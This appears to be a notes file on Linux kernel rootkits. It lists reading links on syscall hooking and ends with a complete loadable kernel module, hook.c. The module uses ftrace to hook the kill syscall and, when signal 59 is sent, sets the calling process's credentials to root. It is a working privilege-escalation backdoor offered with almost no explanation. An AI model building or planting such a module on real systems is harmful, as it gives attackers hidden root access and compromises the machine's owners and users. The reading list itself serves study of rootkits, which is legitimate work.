# Syscall tables
- https://filippo.io/linux-syscall-table/
- https://www.ime.usp.br/~kon/MAC211/syscalls.html

# Read
* [TMPOUT 4](https://tmpout.sh/4/)
  * [The Art of Linux Kernel Rootkits](https://tmpout.sh/4/10.html)
  * [Learn C by creating a Userland Rootkit](https://h0mbre.github.io/Learn-C-By-Creating-A-Rootkit/)
* https://xcellerator.github.io/tags/rootkit/
  * [Linux Rootkits Part 1: Introduction and Workflow](https://xcellerator.github.io/posts/linux_rootkits_01/)
  * [Linux Rootkits Part 2: Ftrace and Function Hooking](https://xcellerator.github.io/posts/linux_rootkits_02/)
  * [Linux Rootkits Part 3: A Backdoor to Root](https://xcellerator.github.io/posts/linux_rootkits_03/)
* https://blog.convisoappsec.com/linux-rootkits-hooking-syscalls/
* http://www.ouah.org/LKM_HACKING.html


# Example
```sh
  dumbledore@infect:~$ cat hook.c
  #include <linux/init.h>
  #include <linux/module.h>
  #include <linux/kernel.h>
  #include <linux/syscalls.h>
  #include "ftrace_helper.h"

  MODULE_LICENSE("GPL");
  MODULE_AUTHOR("et de varginha");
  MODULE_DESCRIPTION("Simples Hook na syscall kill");

  static asmlinkage long(*orig_kill)(const struct pt_regs *);

  static asmlinkage int hook_kill(const struct pt_regs *regs){

      void SpawnRoot(void);

      int signal;
      signal = regs->si;

      if(signal == 59){
          SpawnRoot();
          return 0;
      }

      return orig_kill(regs);
  }

  void SpawnRoot(void){
      struct cred *newcredentials;
      newcredentials = prepare_creds();

      if(newcredentials == NULL){
          return;
      }

      newcredentials->uid.val = 0;
      newcredentials->gid.val = 0;
      newcredentials->suid.val = 0;
      newcredentials->fsuid.val = 0;
      newcredentials->euid.val = 0;

      commit_creds(newcredentials);
  }

  static struct ftrace_hook hooks[] = {
      HOOK("__x64_sys_kill", hook_kill, &orig_kill),
  };

  static int __init mangekyou_init(void){
      int error;
      error = fh_install_hooks(hooks, ARRAY_SIZE(hooks));
      if(error){
          return error;
      }
      return 0;
  }

  static void __exit mangekyou_exit(void){
      fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
  }

  module_init(mangekyou_init);
  module_exit(mangekyou_exit);
```